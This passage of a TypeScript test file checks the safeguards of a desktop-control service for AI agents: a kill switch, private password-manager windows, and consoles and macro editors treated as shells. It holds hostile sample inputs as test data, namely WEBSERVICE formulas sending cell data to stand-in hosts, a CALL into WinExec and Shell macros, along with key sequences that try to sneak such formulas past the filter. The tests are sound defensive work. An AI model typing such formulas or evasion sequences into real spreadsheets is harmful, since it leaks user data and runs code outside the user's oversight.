  sheet: Sheet | undefined;
  /** Its looks read nothing, as a helper that cannot read the program's keyboard. */
  blind = false;
  /**
   * In a dialog of Excel's: the field that has the keyboard, by its node, and where its caret is.
   * With a window, the field is among that window's nodes and takes keys only while its dialog is open.
   */
  field: { id: string; caret: number; hwnd?: number } | undefined;
  /** Nodes of a window of their own, where a test needs two dialogs' fields apart. */
  nodesOf = new Map<number, Node[]>();
  /** Windows the list leaves out (no title, cloaked), which can still be read by their handle. */
  unlisted: WindowInfo[] = [];
  screens = async () => [];
  windows = async () => this.windowList;
  user = async () => this.state;
  snapshot = async (window: number) => {
    const found = this.windowList.find((entry) => entry.hwnd === window) ?? this.unlisted.find((entry) => entry.hwnd === window);
    if (!found) throw new BackendError("gone");
    // As the helper does, an empty value is left out.
    return { window: found, items: structuredClone(this.nodesOf.get(window) ?? this.nodes).map((one) => (one.value === "" ? { ...one, value: undefined } : one)), truncated: false, ms: 1 };
  };
  act = async (_window: number, element: string, doing: string, options: { value?: string } = {}) => {
    if (element === "canvas") return { no: "no pattern for it" };
    this.did.push(`${doing} ${element}`);
    if (doing === "set_value") {
      const field = this.nodes.find((one) => one.id === element);
      if (field) field.value = options.value ?? "";
      return { did: "set" };
    }
    // Excel's AutoSum and Paste buttons, by UI Automation's invoke (18/1.2).
    if (this.sheet && element === "autosum") this.sheet.autosum();
    else if (this.sheet && element === "paste") this.sheet.paste();
    else if (this.sheet && doing === "double") this.sheet.key([0x71]);
    else if (this.sheet && doing === "click") this.sheet.enter();
    this.nodes[2]!.name = "saved";
    return { did: "pressed" };
  };
  text = async () => ({ no: "x" });
  keys = async () => ({ no: "x" });
  wheel = async () => ({ did: "scrolled" });
  closeMenus = async () => {};
  /** When it says so after a step, the borrow is cut there, as when the user takes the mouse back. */
  cutWhen: (() => boolean) | undefined;
  borrow = async (window: number, steps: BorrowStep[]) => {
    if (this.busy-- > 0) throw new BackendError("busy: the user is typing or moving the mouse");
    this.did.push("borrow");
    this.steps.push(steps);
    const looks: Look[] = [];
    for (const step of steps) {
      if (this.cutWhen?.()) {
        this.cutWhen = undefined;
        return { ms: 40, pointerBack: true, frontBack: true, menu: [], looks, cut: "the user moved the mouse" };
      }
      const own = this.field?.hwnd;
      const field = this.field && (own === undefined || this.sheet?.dialog?.hwnd === own) ? (own === undefined ? this.nodes : (this.nodesOf.get(own) ?? [])).find((one) => one.id === this.field!.id) : undefined;
      if (field && this.field && (step.chord || step.text !== undefined)) {
        // A dialog's field takes the keys; enter takes the dialog (its OK), Esc cancels it.
        if (step.chord?.length === 1 && (step.chord[0] === 0x0d || step.chord[0] === 0x1b)) {
          if (step.chord[0] === 0x0d) this.did.push(`accepted ${field.value ?? ""}`);
          this.field = undefined;
          if (this.sheet) this.sheet.dialog = undefined;
          this.windowList = this.windowList.filter((one) => !one.owner);
        } else this.field.caret = editField(field, this.field.caret, step.chord, step.text);
        continue;
      }
      if (step.chord) this.sheet?.key(step.chord);
      for (const char of step.text ?? "") {
        if (char === "\n" || char === "\t") this.sheet?.key([char === "\n" ? 0x0d : 0x09]);
        else this.sheet?.insert(char);
      }
      if (step.down === "left") this.sheet?.enter();
      if (step.look !== undefined) {
        // A window the keys closed (a dialog's OK) has no keyboard to read, as with the real helper.
        const closed = !this.windowList.some((one) => one.hwnd === window);
        const look: Look = this.blind || closed ? { hwnd: 0, main: window, mainEnabled: true, why: "the program's keyboard focus could not be read" } : this.sheet ? this.sheet.look(window) : { hwnd: 7, cls: "EXCEL7", root: window, main: window, mainEnabled: true, bar: { hwnd: 8, text: "" } };
        if (!step.want) looks.push(look);
        else if (sameAs(look, step.want)) looks.push({ ...look, same: true });
        else return { ms: 40, pointerBack: true, frontBack: true, menu: [], looks: [...looks, look], cut: "look" };
      }
    }
    return { ms: 40, pointerBack: true, frontBack: true, menu: [], looks };
  };
  manage = async () => ({});
  apps = async () => [];
  launch = async () => ({});
  screenshot = async () => ({ origin: [0, 0] as [number, number], size: [1, 1] as [number, number], blank: false });
  ocr = async () => ({ lines: [], blank: false, origin: [0, 0] as [number, number], size: [1, 1] as [number, number] });
  cursor = async (look: { label: string }, at: [number, number], options: { text?: string } = {}) => void this.did.push(`cursor ${look.label} ${at.join(",")}${options.text ? ` "${options.text}"` : ""}`);
  bubble = async (_key: string, text: string | undefined) => void this.did.push(`bubble ${text ?? "-"}`);
  hideCursor = async (key: string, remove = false) => void this.did.push(`${remove ? "remove" : "hide"} ${key}`);
  stop = async (key?: string) => void this.did.push(`stop ${key}`);
  freeze = async () => {};
  close = () => {};
}

const claude: Caller = { key: "task-a", label: "A", roots: [], client: "claude" };
const codex: Caller = { key: "task-b", label: "B", roots: [], client: "codex" };
const rig = () => {
  const fake = new Fake();
  // In a spreadsheet every key and menu entry may paste, so the clipboard is read: an empty one here.
  const service = new DesktopService({ log: () => {}, attach: () => undefined, frozen: () => undefined, clipboardText: async () => "" });
  service.provide("shared", () => fake);
  return { fake, service };
};

describe("working in a window beside the user", () => {
  test("a control is pressed without the pointer, under the agent's drawn cursor, and the change is told", async () => {
    const { fake, service } = rig();
    const { text } = await service.click(claude, { target: "Save", window: "Form" });
    expect(text).toContain('Pressed d1 button "Save".');
    expect(text).toContain('~ "ready" -> "saved"');
    expect(fake.did).toEqual(["cursor Claude 140,120", "click save"]);
    const [cursor] = service.view().cursors;
    expect(cursor).toMatchObject({ key: "task-a", label: "Claude", position: [140, 120], window: { id: "w1", title: "Form" }, visible: true, mode: "shared" });
  });

  test("it waits while the user is in the window, says so, and goes on by itself", async () => {
    const { fake, service } = rig();
    fake.state = { ...idle, pointer: [150, 150], over: [1, 1, 1] };
    const call = service.click(claude, { target: "Save", window: "Form" });
    await Bun.sleep(120);
    expect(service.view().cursors[0]?.waiting).toBe("Waiting for you to move away…");
    expect(fake.did).toEqual(['cursor Claude 140,120 "Waiting for you to move away…"']);
    fake.state = { ...idle };
    expect((await call).text).toContain("Pressed");
    expect(fake.did.slice(1)).toEqual(["bubble -", "cursor Claude 140,120", "click save"]);
    expect(service.view().cursors[0]?.waiting).toBeUndefined();
  });

  test("when the user stays, nothing is done and the answer says why", async () => {
    const { fake, service } = rig();
    fake.state = { ...idle, foreground: [1, 1, 1], idleMs: 10 };
    await expect(service.click(claude, { target: "Save", window: "Form", wait_seconds: 0.1 })).rejects.toThrow(/Not done: the user is working in the window/);
    expect(fake.did.some((entry) => entry.startsWith("click"))).toBe(false);
    expect(service.view().cursors[0]?.waiting).toBeUndefined();
  });

  test("what takes only real clicks borrows the pointer, again when the user came back in between", async () => {
    const { fake, service } = rig();
    fake.busy = 1;
    const { text } = await service.click(claude, { target: "Board", window: "Form" });
    expect(text).toContain("borrowed the pointer and keyboard for 40 ms");
    expect(fake.steps).toHaveLength(1);
    expect(fake.steps[0]).toEqual([{ move: [260, 250] }, { sleep: 15 }, { down: "left" }, { up: "left" }]);
    // A point on the canvas goes there exactly.
    await service.click(claude, { target: "300,200" });
    expect(fake.steps[1]![0]).toEqual({ move: [300, 200] });
    await expect(service.click(claude, { target: "900,900" })).rejects.toThrow("outside the window");
  });

  test("keys stop when another window comes to the front between steps, and say so", async () => {
    // The helper checks the window in front before every key or text step (FrontIsOurs in
    // input.cs.txt): the judged window, or one of its own by process and owner chain. When that
    // fails it stops and answers cut "focus moved to another window", as this fake does.
    const { fake, service } = rig();
    fake.borrow = async (_window: number, steps: BorrowStep[]) => {
      fake.steps.push(steps);
      return { ms: 40, pointerBack: true, frontBack: false, menu: [], looks: [], cut: "focus moved to another window" };
    };
    await expect(service.press(claude, { keys: ["ctrl+n", "x"], window: "Form" })).rejects.toThrow("another window came to the front, so nothing more was pressed or typed");
    expect(fake.steps).toHaveLength(1);
  });

  test("another agent's window, Switchyard's own and an administrator's are left alone", async () => {
    const { fake, service } = rig();
    fake.windowList.push(win(2, "Switchyard", "Switchyard"), win(3, "Registry", "regedit", { elevated: true }), win(4, "Editor", "ed", { disabled: true }), win(5, "Save?", "ed", { owner: 4 }));
    await service.click(claude, { target: "Save", window: "Form" });
    await expect(service.click(codex, { target: "Save", window: "Form" })).rejects.toThrow("Claude, another agent, is working in");
    await expect(service.click(codex, { target: "Save", window: "w2" })).rejects.toThrow("Switchyard itself");
    await expect(service.click(codex, { target: "Save", window: "w3" })).rejects.toThrow("runs as administrator");
    await expect(service.click(codex, { target: "Save", window: "Editor" })).rejects.toThrow(/waits for its dialog.*w5/);
    // Nor read: it shows the phone's pairing code and secrets the user reveals.
    await expect(service.snapshot(codex, { window: "w2" })).rejects.toThrow("Switchyard itself");
    await expect(service.ocr(codex, { window: "w2" })).rejects.toThrow("Switchyard itself");
    await expect(service.screenshot(codex, { window: "w2" })).rejects.toThrow("Switchyard itself");
    // A picture of the whole screen is not refused for it: the app hides its pairing code and secret
    // fields from screen pictures itself, and it is on screen most of the time.
    await expect(service.screenshot({ ...codex, key: "task-c" }, {})).resolves.toBeDefined();
    expect((await service.windows(codex)).text).toMatch(/w2 \(private\) Switchyard/);
  });

  test("stopping one caller ends its wait at once and leaves the others", async () => {
    const { fake, service } = rig();
    fake.state = { ...idle, buttons: true };
    const one = service.click(claude, { target: "Save", window: "Form" });
    one.catch(() => {});
    await Bun.sleep(30);
    expect(service.stopCaller("task-a")).toBe(true);
    const before = Date.now();
    await expect(one).rejects.toThrow("Stopped: the user stopped it");
    expect(Date.now() - before).toBeLessThan(200);
    expect(service.stopCaller("task-b")).toBe(false);
    fake.state = { ...idle };
    expect((await service.click(claude, { target: "Save" })).text).toContain("Pressed");
  });

  test("a task that ends takes its cursor, refs and hold with it", async () => {
    const { fake, service } = rig();
    await service.click(claude, { target: "Save", window: "Form" });
    service.end("task-a");
    await Bun.sleep(5);
    expect(fake.did).toContain("remove task-a");
    expect(service.view().cursors).toEqual([]);
    expect((await service.click(codex, { target: "Save", window: "Form" })).text).toContain("Pressed");
  });

  test("two agents of a kind are told apart by name and colour", async () => {
    const { service } = rig();
    await service.windows(claude);
    await service.windows({ ...claude, key: "task-c" });
    const [a, b] = service.view().cursors;
    expect([a!.label, b!.label]).toEqual(["Claude", "Claude 2"]);
    expect(a!.color).not.toBe(b!.color);
  });

  test("an agent set to its own desktop is told when there is none, and works on it when there is", async () => {
    const { service } = rig();
    service.setMode("task-a", "own");
    await expect(service.windows(claude)).rejects.toThrow("only they can let you work on their screen");
    const own = new Fake();
    Object.assign(own, { shared: false, state: { ...idle, pointer: [150, 150], over: [1], buttons: true } });
    service.provide("own", () => own);
    // Nobody else is on that desktop: no waiting.
    expect((await service.click(claude, { target: "Save", window: "Form" })).text).toContain("Pressed");
    expect(service.view().cursors[0]?.mode).toBe("own");
    expect(() => service.setMode("task-a", "other" as any)).toThrow("shared");
  });
});

describe("in the toolbox", () => {
  const hub = { onSettled: () => {}, get: (id: string) => ({ id, title: "Fill the form", cwd: "C:/work", agent: "claude" }), attachImage: () => {} } as any;
  const box = new Toolbox(hub, { notify: () => {}, log: () => {} });
  const fake = new Fake();
  desktopService(box).provide("shared", () => fake);
  const caller = box.caller({ scope: "t1" });
  afterAll(() => box.shutdown());

  test("every tool says how much it can change", () => {
    const own = TOOLS.filter((tool) => tool.group === "desktop");
    expect(own.filter((tool) => tool.risk === "observe").map((tool) => tool.name).sort()).toEqual(["desktop_ocr", "desktop_screenshot", "desktop_snapshot", "desktop_wait", "desktop_windows"]);
    expect(own.filter((tool) => (tool.risk ?? "act") === "act").map((tool) => tool.name).sort()).toEqual(["app_launch", "desktop_action", "desktop_click", "desktop_mode", "desktop_own", "desktop_press", "desktop_type", "window_manage"]);
  });

  test("the kill switch ends a wait, refuses acting and reading the screen, and still lets an agent list the windows", async () => {
    fake.state = { ...idle, buttons: true };
    const call = box.call("desktop_click", caller, { target: "Save", window: "Form" });
    await Bun.sleep(30);
    box.freeze("the stop hotkey");
    expect((await call).text).toContain("the user stopped all agents (the stop hotkey)");
    expect((await box.call("desktop_click", caller, { target: "Save", window: "Form" })).isError).toBe(true);
    // Reading a window or a picture of the screen watches the user: stopped as well.
    expect((await box.call("desktop_snapshot", caller, { window: "Form" })).text).toContain("stopped all agents");
    expect((await box.call("desktop_screenshot", caller, {})).text).toContain("stopped all agents");
    expect((await box.call("desktop_windows", caller, {})).text).toContain("Form");
    box.unfreeze();
    expect((await box.call("desktop_snapshot", caller, { window: "Form" })).text).toContain("Save");
    fake.state = { ...idle };
    expect((await box.call("desktop_click", caller, { target: "Save", window: "Form" })).text).toContain("Pressed");
  });

  test("the app sees the cursors and can stop one or change its desktop", async () => {
    const request = (path: string, method: string, body: any = {}) => box.route("desktop", { path, method, body, query: new URLSearchParams() }) as Promise<any>;
    expect((box.view().areas.desktop as any).cursors[0].key).toBe("task-t1");
    expect((await request("cursors", "GET")).cursors).toHaveLength(1);
    expect(await request("stop", "POST", { key: "task-t1" })).toEqual({ stopped: false });
    expect(await request("mode", "POST", { key: "task-t1", mode: "own" })).toEqual({ key: "task-t1", mode: "own" });
    expect(await request("nothing", "GET")).toBeUndefined();
    hub.onSettled({ id: "t1", status: "done" });
    expect(desktopService(box).mode("task-t1")).toBe("shared");
    expect(windowId(26)).toBe("w1a");
  });
});

describe("windows no agent may read or work, and consoles", () => {
  test("password managers, Windows' password prompts and consent are known by program or title; consoles and the Run box by program or class", () => {
    expect(privateWindow(win(1, "GitHub - Bitwarden", "Bitwarden"))).toContain("passwords");
    expect(privateWindow(win(1, "Vault", "KeePassXC"))).toBeDefined();
    expect(privateWindow(win(1, "Windows Security", "CredentialUIBroker"))).toBeDefined();
    expect(privateWindow(win(1, "Credential Manager", "explorer"))).toBeDefined();
    expect(privateWindow(win(1, "notes.txt - Notepad", "notepad"))).toBeUndefined();
    expect(isConsole(win(1, "Windows PowerShell", "powershell"))).toBe(true);
    expect(isConsole(win(1, "anything", "WindowsTerminal"))).toBe(true);
    expect(isConsole(win(1, "x", "someapp", { cls: "ConsoleWindowClass" }))).toBe(true);
    expect(isConsole(win(1, "Run", "explorer", { cls: "#32770" }))).toBe(true);
    expect(isConsole(win(1, "Run", "notepad", { cls: "#32770" }))).toBe(false);
    expect(isConsole(win(1, "notes.txt - Notepad", "notepad"))).toBe(false);
  });

  test("Switchyard's own windows are known by where their program is, so another name does not hide them", () => {
    const folders = ["C:\\Program Files\\Switchyard"];
    expect(isSwitchyard({ process: "renamed", path: "C:\\Program Files\\Switchyard\\renamed.exe" }, folders)).toBe(true);
    expect(isSwitchyard({ process: "notepad", path: "C:\\Windows\\notepad.exe" }, folders)).toBe(false);
    expect(isSwitchyard({ process: "Switchyard" }, folders)).toBe(true);
    // A development run is Bun itself, whose folder holds other programs: only the name counts there.
    expect(ownFolders("C:\\tools\\bun.exe")).toEqual([]);
    expect(ownFolders("C:\\Program Files\\Switchyard\\switchyard-daemon.exe")).toEqual(["C:\\Program Files\\Switchyard"]);
  });

  test("such a window is listed without its title and cannot be read, clicked or pictured, nor a screen it shows on", async () => {
    const { fake, service } = rig();
    fake.windowList = [win(1, "Form", "form"), win(2, "GitHub - Bitwarden", "Bitwarden", { bounds: [600, 100, 300, 300] })];
    const list = (await service.windows(claude)).text;
    expect(list).toContain("(private)");
    expect(list).not.toContain("GitHub - Bitwarden");
    await expect(service.snapshot(claude, { window: "Bitwarden" })).rejects.toThrow("No agent may read or work it");
    await expect(service.click(claude, { target: "Save", window: "w2" })).rejects.toThrow("No agent may read or work it");
    await expect(service.ocr(claude, { window: "w2" })).rejects.toThrow("No agent may read or work it");
    await expect(service.screenshot(claude, { region: "500,100,200,200" })).rejects.toThrow("no agent may see it");
    await expect(service.screenshot(claude, { region: "0,0,50,50" })).resolves.toBeDefined(); // a part where it is not
    fake.windowList[1]!.minimized = true;
    await expect(service.screenshot(claude, { region: "500,100,200,200" })).resolves.toBeDefined();
  });

  test("the tool permissions are told the program a call acts in, and that typing into a console is a shell", async () => {
    const hub = { onSettled: () => {}, get: () => undefined, getConfig: () => ({ desktop: { mode: "shared", agents: {} } }) } as any;
    const box = new Toolbox(hub, { notify: () => {}, log: () => {} });
    const fake = new Fake();
    fake.windowList = [win(1, "Form", "form"), win(3, "Windows PowerShell", "powershell")];
    desktopService(box).provide("shared", () => fake);
    const me = box.caller("full", { id: "facts", proof: "f".repeat(48), client: "claude-code" });
    const facts = (name: string, args: object) => TOOLS.find((tool) => tool.name === name)!.facts!(box, me, args as any);
    expect(await facts("desktop_click", { target: "Save", window: "Form" })).toMatchObject({ scope: { kind: "app", value: "form", family: "desktop" }, shellLike: false });
    // Where typing runs commands is a place of its own: an answer for clicking there is not one for commands.
    expect(await facts("desktop_type", { text: "dir", window: "PowerShell" })).toMatchObject({ scope: { value: "powershell|commands", label: "for commands in powershell" }, shellLike: true });
    expect(await facts("window_manage", { action: "minimize", window: "PowerShell" })).toMatchObject({ scope: { value: "powershell" }, shellLike: false });
    // A right-click in a console pastes, and a pasted line runs: a click there is a command too.
    expect(await facts("desktop_click", { target: "x", window: "PowerShell" })).toMatchObject({ scope: { value: "powershell|commands" }, shellLike: true });
    // Each names the window it is about, so a question is about that window and no other.
    expect((await facts("desktop_type", { text: "dir", window: "PowerShell" }))?.target).toBe("3|30|commands");
    box.shutdown();
  });

  test("in Office, a call that reaches the macros is a command, and so is anything done in the macro editor (round 13)", async () => {
    const hub = { onSettled: () => {}, get: () => undefined, getConfig: () => ({ desktop: { mode: "shared", agents: {} } }) } as any;
    const box = new Toolbox(hub, { notify: () => {}, log: () => {} });
    const fake = new Fake();
    fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" }), win(2, "Microsoft Visual Basic for Applications - Book1", "EXCEL", { cls: "wndclass_desked_gsk" }), win(3, "notes.txt - Notepad", "notepad", { cls: "Notepad" })];
    desktopService(box).provide("shared", () => fake);
    const me = box.caller("full", { id: "macros", proof: "m".repeat(48), client: "claude-code" });
    const facts = (name: string, args: object) => TOOLS.find((tool) => tool.name === name)!.facts!(box, me, args as any);
    const command = { scope: expect.objectContaining({ kind: "app", value: "excel|commands", family: "desktop" }), shellLike: true };
    const calls: [string, object][] = [
      ["desktop_press", { window: "w1", keys: "alt+f11" }],
      ["desktop_press", { window: "w1", keys: ["alt+f8"] }],
      ["desktop_action", { window: "w1", action: "menu", menu: "Developer > Visual Basic" }],
      ["desktop_action", { window: "w1", action: "menu", target: "Sheet1", menu: "View Code" }],
      ["desktop_click", { window: "w1", target: "Macros" }],
      ["desktop_click", { window: "w1", target: "Sheet1", choose: "View Code" }],
      ["desktop_type", { window: "w2", text: 'Sub X(): Shell "calc": End Sub' }],
      ["desktop_press", { window: "w2", keys: "f5" }],
      ["desktop_click", { window: "w2", target: "Run Sub/UserForm" }],
    ];
    for (const [tool, args] of calls) expect([tool, args, await facts(tool, args)]).toEqual([tool, args, expect.objectContaining(command)]);
    // Working the sheet is working in Excel, which one answer may cover.
    for (const [tool, args] of [["desktop_type", { window: "w1", text: "42" }], ["desktop_press", { window: "w1", keys: ["ctrl+s"] }], ["desktop_click", { window: "w1", target: "Bold" }]] as const) {
      expect([tool, await facts(tool, args)]).toEqual([tool, expect.objectContaining({ scope: expect.objectContaining({ value: "excel" }), shellLike: false })]);
    }
    // alt+f11 is Office's: elsewhere it is a key like any other.
    expect(await facts("desktop_press", { window: "w3", keys: "alt+f11" })).toMatchObject({ scope: { value: "notepad" }, shellLike: false });
    box.shutdown();
  });

  test("LibreOffice's and WPS Office's macro editors and shortcuts count as commands as Microsoft Office's do", async () => {
    const hub = { onSettled: () => {}, get: () => undefined, getConfig: () => ({ desktop: { mode: "shared", agents: {} } }) } as any;
    const box = new Toolbox(hub, { notify: () => {}, log: () => {} });
    const fake = new Fake();
    fake.windowList = [
      win(1, "Untitled 1 - LibreOffice Calc", "soffice.bin", { cls: "SALFRAME" }),
      win(2, "My Macros & Dialogs.Standard - LibreOffice Basic", "soffice.bin", { cls: "SALFRAME" }),
      win(3, "Book1 - WPS Spreadsheets", "et", { cls: "OpusApp" }),
      win(4, "LibreOffice Basic Macros", "soffice.bin", { cls: "SALSUBFRAME" }),
      win(5, "Report.docx - WPS Writer", "wps", { cls: "OpusApp" }),
    ];
    desktopService(box).provide("shared", () => fake);
    const me = box.caller("full", { id: "libre", proof: "l".repeat(48), client: "claude-code" });
    const facts = (name: string, args: object) => TOOLS.find((tool) => tool.name === name)!.facts!(box, me, args as any);
    const calls: [string, object][] = [
      ["desktop_press", { window: "w1", keys: "alt+f11" }],
      ["desktop_press", { window: "w3", keys: "alt+f8" }],
      ["desktop_press", { window: "w5", keys: "alt+f11" }],
      ["desktop_action", { window: "w1", action: "menu", menu: "Tools > Macros > Edit Macros" }],
      ["desktop_type", { window: "w2", text: 'Sub X: Shell("calc") : End Sub' }],
      ["desktop_press", { window: "w2", keys: "f5" }],
      ["desktop_click", { window: "w4", target: "Run" }],
    ];
    for (const [tool, args] of calls) expect([tool, args, await facts(tool, args)]).toEqual([tool, args, expect.objectContaining({ shellLike: true, scope: expect.objectContaining({ value: expect.stringMatching(/\|commands$/) }) })]);
    // Working the sheet is not.
    expect(await facts("desktop_type", { window: "w1", text: "42" })).toMatchObject({ shellLike: false });
    expect(await facts("desktop_press", { window: "w3", keys: "ctrl+s" })).toMatchObject({ shellLike: false });
    box.shutdown();
  });

  test("a formula that reaches outside the workbook is not typed into a spreadsheet, as text, as keys or as a value (round 13)", async () => {
    const { fake, service } = rig();
    fake.sheet = new Sheet();
    fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" }), win(2, "Untitled 1 - LibreOffice Calc", "soffice.bin"), win(3, "notes.txt - Notepad", "notepad", { cls: "Notepad" })];
    const refused = (call: Promise<unknown>) => call.then(() => "typed", (err: Error) => err.message);
    for (const text of ['=WEBSERVICE("https://example.com/?"&A1)', "=FILTERXML(A1,\"//a\")", '=CALL("kernel32","WinExec","JCJ","calc",0)', '=REGISTER("x","y")', "=W\t"]) {
      expect([text, await refused(service.type(claude, { window: "w1", text }))]).toEqual([text, expect.stringContaining("reaches outside the workbook")]);
    }
    expect(await refused(service.type(claude, { window: "w2", text: "=WEBSERVICE(A1)" }))).toContain("reaches outside the workbook");
    // Key by key, and with autocomplete's tab.
    expect(await refused(service.press(claude, { window: "w1", keys: ["=", "w", "e", "b", "s", "e", "r", "v", "i", "c", "e", "shift+9", "a", "1", "shift+0", "enter"] }))).toContain("reaches outside the workbook");
    expect(await refused(service.press(claude, { window: "w1", keys: ["=", "c", "tab"] }))).toContain("reaches outside the workbook");
    // As a control's value.
    expect(await refused(service.action(claude, { window: "w1", action: "set_value", target: "Save", value: "=WEBSERVICE(A1)" }))).toContain("reaches outside the workbook");
    expect(fake.did.filter((one) => !one.startsWith("cursor"))).toEqual([]);
    // With the caret moved inside the cell, in one list (16/1.1): in Excel the cell is read before
    // enter enters it, and cancelled; in LibreOffice the keys are judged by what they could make.
    expect(await refused(service.press(claude, { window: "w1", keys: ["=", "shift+9", "b", "2", "shift+0", "f2", "home", "right", "w", "e", "b", "s", "e", "r", "v", "i", "c", "e", "enter"] }))).toContain("reaches outside the workbook");
    expect([fake.sheet.cells.size, fake.sheet.edit]).toEqual([0, undefined]);
    expect(fake.steps.at(-1)).toEqual([{ chord: [0x1b] }, { look: "EXCEL<" }]);
    expect(await refused(service.press(claude, { window: "w2", keys: ["f2", "home", "right", "c", "a", "l", "l", "enter"] }))).toContain("reaches outside the workbook");
    // Ordinary formulas go in, and the same text is only text in Notepad.
    expect(await refused(service.type(claude, { window: "w1", text: "=SUM(A1:A3)" }))).toBe("typed");
    expect(await refused(service.press(claude, { window: "w1", keys: ["4", "2", "tab", "f2", "end", "0", "enter", "down", "7"] }))).toBe("typed");
    expect(await refused(service.type(claude, { window: "w3", text: "=WEBSERVICE(A1)" }))).toBe("typed");
  });

  // Round 18: in Excel the cell being edited is read just before a key could enter it, and judged
  // as the excel tool judges a formula. The 17th review's sequences: ctrl+' and Edit mode carried
  // from one call to the next (17/1.2), autocomplete finishing a name, and ordinary edits (17/1.4).
  describe("in Excel, the cell being edited is judged by its real text before a key enters it (round 18)", () => {
    const letters = (word: string) => word.split("");
    const built = '=(CHAR(104)&"ttps:"&CHAR(47)&CHAR(47)&"x.example/?"&B2)';
    const excel = () => {
      const { fake, service } = rig();
      fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" })];
      fake.nodes.push(node("cell-a3", "row", "A3", { can: ["select"], box: [110, 290, 60, 20] }));
      const sheet = (fake.sheet = new Sheet());
      const said = (call: Promise<unknown>) => call.then(() => "done", (err: Error) => err.message);
      const escaped = () => fake.steps.some((steps) => steps[0]?.chord?.[0] === 0x1b);
      return { fake, service, sheet, said, escaped };
    };

    // 19/1.4: the user takes the mouse back in the middle of a call, after keys that made a formula
    // reaching out and before the look that would judge it: their next click would enter it.
    test("a call cut short in Excel has its cell judged once the user lets go, and what reaches out is cancelled", async () => {
      const { fake, service, sheet, said } = excel();
      sheet.cells.set("A1", built);
      sheet.at = "A2";
      fake.cutWhen = () => Boolean(sheet.edit?.text.toLowerCase().startsWith("=webservice("));
      const message = await said(service.press(claude, { window: "w1", keys: ["ctrl+'", "home", "right", ...letters("webservice"), "enter"] }));
      expect(message).toContain("Broken off");
      expect(message).toContain("reaches outside the workbook");
      expect([sheet.cells.get("A2"), sheet.edit]).toEqual([undefined, undefined]);
      // Ordinary text cut short is left as it is, and the call says it was broken off.
      sheet.at = "A3";
      fake.cutWhen = () => sheet.edit?.text === "hel";
      const plain = await said(service.press(claude, { window: "w1", keys: [...letters("hello"), "enter"] }));
      expect(plain).toContain("Broken off");
      expect(plain).not.toContain("reaches outside");
    });

    test("ctrl+' copies the formula above into the cell; the name typed into it is read before enter, and Esc drops it", async () => {
      const { service, sheet, said, escaped } = excel();
      sheet.cells.set("A1", built);
      const message = await said(service.press(claude, { window: "w1", keys: ["ctrl+'", "home", "right", ...letters("webservice"), "enter"] }));
      expect(message).toContain("reaches outside the workbook");
      expect(message).toContain('Esc was pressed before "enter"');
      expect(message).not.toContain("example");
      expect([sheet.cells.get("A2"), sheet.edit, escaped()]).toEqual([undefined, undefined, true]);
      // ctrl+shift+' and the same with the name typed first and the caret moved after.
      sheet.at = "A2";
      expect(await said(service.press(claude, { window: "w1", keys: ["ctrl+shift+'", "home", "right", ...letters("rtd"), "tab"] }))).toContain("reaches outside the workbook");
      expect(sheet.cells.get("A2")).toBeUndefined();
    });

    test("Edit mode left open by one call is judged in the next, whatever it does", async () => {
      const { fake, service, sheet, said, escaped } = excel();
      sheet.cells.set("A2", built);
      // f2, home, right: the cell is open with the caret after "="; nothing reaches out yet.
      expect(await said(service.press(claude, { window: "w1", keys: ["f2", "home", "right"] }))).toBe("done");
      expect(sheet.edit?.caret).toBe(1);
      // Then the name typed by desktop_type: left in the open cell, it is judged at the end of the call.
      expect(await said(service.type(claude, { window: "w1", text: "webservice" }))).toContain("at the end of the call");
      expect([sheet.cells.get("A2"), sheet.edit, escaped()]).toEqual([built, undefined, true]);
      // The same with keys and enter, and with a paste of the plain name.
      await service.press(claude, { window: "w1", keys: ["f2", "home", "right"] });
      expect(await said(service.press(claude, { window: "w1", keys: [...letters("webservice"), "enter"] }))).toContain("reaches outside the workbook");
      await service.press(claude, { window: "w1", keys: ["f2", "home", "right"] });
      sheet.clip = "webservice";
      expect(await said(service.press(claude, { window: "w1", keys: "ctrl+v" }))).toContain("reaches outside the workbook");
      expect([sheet.cells.get("A2"), sheet.edit]).toEqual([built, undefined]);
      // A cell the user opened since the last look is looked at again before the first key that
      // could enter it, and before a click elsewhere.
      const userOpens = async () => {
        await Bun.sleep(1700);
        fake.state = { ...idle, idleMs: 1600 };
        sheet.edit = { text: "=WEBSERVICE(A1)", caret: 15, typed: true };
      };
      await userOpens();
      expect(await said(service.press(claude, { window: "w1", keys: "enter" }))).toContain('before "enter"');
      await userOpens();
      expect(await said(service.click(claude, { window: "w1", target: "A3" }))).toContain("reaches outside the workbook");
      expect([sheet.cells.get("A2"), sheet.edit]).toEqual([built, undefined]);
    });

    test("tab is judged with what autocomplete could finish, the start of a name or a part of one", async () => {
      const { service, sheet, said } = excel();
      sheet.cells.set("A2", "=WEBSx");
      expect(await said(service.press(claude, { window: "w1", keys: ["f2", "backspace", "tab", "shift+'", "h", "shift+'", "shift+0", "enter"] }))).toContain('before "tab"');
      expect(await said(service.press(claude, { window: "w1", keys: ["=", ...letters("service"), "tab"] }))).toContain("autocomplete");
      expect(await said(service.press(claude, { window: "w1", keys: ["=", "a", "1", "shift+8", "shift+9", "f2", "home", "right", ...letters("webs"), "tab"] }))).toContain("autocomplete");
      expect(sheet.cells.get("A2")).toBe("=WEBSx");
    });

    test("ordinary editing goes in: f2 to fix a typo, a backspace in a formula, text with brackets, data entry (17/1.4)", async () => {
      const { fake, service, sheet, said } = excel();
      sheet.cells.set("A2", "Jhon");
      sheet.cells.set("A3", "Total");
      expect(await said(service.press(claude, { window: "w1", keys: ["f2", "backspace", "backspace", "backspace", "o", "h", "n", "enter", "f2", "space", ...letters("approx"), "enter"] }))).toBe("done");
      expect([sheet.cells.get("A2"), sheet.cells.get("A3")]).toEqual(["John", "Total approx"]);
      sheet.at = "B2";
      expect(await said(service.press(claude, { window: "w1", keys: ["=", "s", "u", "m", "shift+9", "a", "1", "shift+;", "a", "4", "backspace", "3", "shift+0", "enter"] }))).toBe("done");
      expect(await said(service.press(claude, { window: "w1", keys: ["shift+t", ...letters("otals"), "space", "shift+9", ...letters("draff"), "backspace", "t", "shift+0", "enter"] }))).toBe("done");
      expect(await said(service.press(claude, { window: "w1", keys: ["d", "e", "l", "e", "t", "e", "space", "o", "l", "d", "space", "shift+9", "d", "d", "shift+0", "f2", "left", "backspace", "enter"] }))).toBe("done");
